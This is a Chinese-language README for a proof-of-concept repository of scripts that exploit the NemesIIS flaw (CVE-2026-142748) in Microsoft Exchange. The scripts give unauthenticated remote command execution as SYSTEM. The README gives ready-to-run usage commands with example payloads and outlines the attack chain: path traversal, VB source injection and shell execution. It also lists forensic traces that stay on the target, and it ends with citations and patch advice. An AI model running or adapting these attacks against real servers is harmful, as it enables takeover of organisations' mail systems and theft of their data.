# NemesIIS Exchange 443 / 444 PoC

基于公开披露的 **NemesIIS（CVE-2026-142748）** 和公开攻击样本，对 Microsoft Exchange 443、444 场景制作的复现与适配脚本。

> 仅用于你拥有或明确获准测试的系统。脚本会在目标上触发 ASP.NET 动态编译并执行命令，不要用于未授权目标。

## 文件

```text
443/nemesiis-exchange-443.py   Exchange 前端 443 / EWS，两段请求
444/nemesiis-exchange-444.py   Exchange Back End 444 / PushNotifications，单段请求
```

两个脚本均只使用 Python 标准库，不需要第三方 Python 包。

## 已验证环境

在受控实验环境中验证了未安装 2026 年 12 月修复更新的 Exchange：

- Exchange SE RTM `15.2.2562.17`
- Exchange `15.1.2507.6`
- 默认配置、无 Cookie、无 Authorization、无账号密码
- 成功执行任意命令，测试环境中的返回身份为 `nt authority\system`

以上结果不代表所有 Exchange 版本或已安装修复更新的环境都可利用。

## 443 / EWS

```bash
python3 443/nemesiis-exchange-443.py \
  --host exchange.example.com \
  --cmd 'whoami'
```

经 HTTP CONNECT 代理：

```bash
python3 443/nemesiis-exchange-443.py \
  --host exchange.example.com \
  --proxy 127.0.0.1:7897 \
  --cmd 'whoami'
```

未指定 `--target-server` 时，脚本会通过相同的直连或代理通道：

1. 读取 TLS 证书的 subjectAltName；
2. 请求 `/owa/` 获取 `X-FEServer`；
3. 优先选择与短主机名匹配的 FQDN。

也可以手动指定后端 FQDN：

```bash
python3 443/nemesiis-exchange-443.py \
  --host exchange.example.com \
  --target-server EX01.example.local \
  --cmd 'whoami'
```

实现概要：

- `POST`、非空 XML body、`X-TargetServer` 和 `/wssecurity/x509cert` 进入 EWS 后端；
- `...%20` 路径穿越到 `Owa/popout.aspx`；
- 嵌套 `ASP.global_asax` 处理 EWS 生成 Page 类的编译依赖；
- 第一段通过 `Shell` 执行命令，将输出重定向到随机临时文件；
- 第二段通过 `HttpResponse.WriteFile` 返回文件内容。

## 444 / Exchange Back End

短命令可直接放在路径 payload 中：

```bash
python3 444/nemesiis-exchange-444.py \
  --host exchange.example.com \
  --cmd 'whoami'
```

需要空格、斜杠或更长的命令时，通过 `X` 请求头传入：

```bash
python3 444/nemesiis-exchange-444.py \
  --host exchange.example.com \
  --header \
  --cmd 'cmd /c echo PWNED && whoami'
```

实现概要：

- 匿名 `/PushNotifications/` 应用；
- 纯长度条件触发 legacy `...` 路径归一化，穿越到 `Owa/popout.aspx`；
- VB `#ExternalSource` 源码注入；
- `Shared Sub New` 中通过 `WScript.Shell.Exec` 执行并直接回显。

## 预期成功输出

```text
nt authority\system
```

HTTP 200 本身不等于命令执行成功；必须看到所执行命令的真实输出。重复执行需要新的随机路径，以避免复用已运行的编译缓存。

## 目标侧痕迹

- 会在 ASP.NET 临时编译目录留下动态编译产物。
- 443 脚本会创建 `C:\Windows\Temp\nem443-*.txt` 命令输出文件。
- 当前脚本不会自动清理上述目标侧文件。

## 公开资料与出处

本仓库是公开漏洞的 Exchange 场景复现、适配和稳定化，不是新漏洞披露。

- Searchlight Cyber： [NemesIIS: The Path to RCE in Microsoft IIS](https://www.slcyber.io/research/nemesiis-writeup)
- Microsoft Security： [Critical ASP.NET and IIS vulnerabilities: Exploitation, mitigation, and Microsoft guidance](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/)
- 长亭安全应急响应中心： [NemesIIS 多环境复现与检测处置](https://mp.weixin.qq.com/s/bK7H3Lp1FiGtr2EN4McRSw)
- MSRC： [CVE-2026-142748](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748)

## 修复

安装 2026 年 12 月 8 日发布的适用 .NET Framework 安全更新，并按微软要求**重启服务器**。仅重启 IIS 或回收应用程序池不足以完成修复。具体修复版本和缓解措施以 MSRC 与微软官方指导为准。
